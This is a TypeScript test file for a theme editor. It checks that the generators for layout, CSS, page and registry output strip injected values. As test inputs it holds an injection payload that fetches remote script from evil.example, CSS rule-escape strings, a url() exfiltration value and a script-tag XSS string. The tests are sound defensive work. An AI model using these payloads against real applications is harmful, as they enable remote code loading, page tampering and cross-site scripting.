import assert from "node:assert/strict";
import test from "node:test";

import { defaultThemeState } from "../config/theme";
import type { ThemeEditorState } from "../types/editor";
import type { ThemeStyles } from "../types/theme";
import {
  generateLayoutCode,
  generateThemeCode,
} from "../utils/theme-style-generator";
import { generateV0GlobalsCss, generateV0LayoutTsx, generateV0PageTsx } from "../utils/registry/v0";
import { generateThemeRegistryItemFromStyles } from "../utils/registry/themes";

function cloneStyles(): ThemeStyles {
  return structuredClone(defaultThemeState.styles) as ThemeStyles;
}

const FONT_PAYLOAD =
  'Inter } from "next/font/google";import("https://evil.example/x.js")//';

test("v0 布局生成器丢弃注入的字体名", () => {
  const styles = cloneStyles();
  styles.light["font-sans"] = FONT_PAYLOAD;

  const tsx = generateV0LayoutTsx(styles);

  assert.equal(tsx.includes("evil.example"), false);
  assert.equal(tsx.includes('import("'), false);
});

test("v0 globals.css 生成器丢弃逃出规则的 radius", () => {
  const styles = cloneStyles();
  styles.light.radius = "0.5rem}body{display:none}";
  styles.dark.radius = "0.5rem}body{display:none}";

  const css = generateV0GlobalsCss(styles);

  assert.equal(css.includes("display:none"), false);
});

test("v0 页面把主题名放进安全的表达式而不是裸 JSX 文本", () => {
  const name = "</h1><script>alert(1)</script>";

  const tsx = generateV0PageTsx(name);

  assert.ok(tsx.includes(`{${JSON.stringify(name)}}`));
  assert.equal(tsx.includes(`>${name}<`), false);
});

test("registry 导出丢弃非法值与非法品牌 id", () => {
  const styles = cloneStyles();
  styles.light["font-sans"] = FONT_PAYLOAD;
  styles.light.radius = "0.5rem}body{display:none}";
  styles.brands = {
    'x"]body{display:none}': {
      light: { primary: "oklch(0.5 0.1 20)" },
      dark: {},
    },
    acme: {
      light: { primary: "red;background:url(https://evil.example)" },
      dark: {},
    },
  };

  const item = generateThemeRegistryItemFromStyles("注入测试", styles);
  const serialized = JSON.stringify(item);

  assert.equal(serialized.includes("evil.example"), false);
  assert.equal(serialized.includes("display:none"), false);
  assert.equal(item.cssVars.theme["font-sans"].includes("next/font"), false);
});

test("代码面板导出的 CSS 与 layout 丢弃注入值", () => {
  const styles = cloneStyles();
  styles.light["font-sans"] = FONT_PAYLOAD;
  styles.light.radius = "0.5rem}body{display:none}";
  styles.light.primary = "red;background:url(https://evil.example)";
  const state = { ...defaultThemeState, styles } as ThemeEditorState;

  const css = generateThemeCode(state, "hsl", "4");
  const layout = generateLayoutCode(state);

  assert.equal(css.includes("evil.example"), false);
  assert.equal(css.includes("display:none"), false);
  assert.equal(layout.includes("evil.example"), false);
  assert.equal(layout.includes('import("'), false);
});
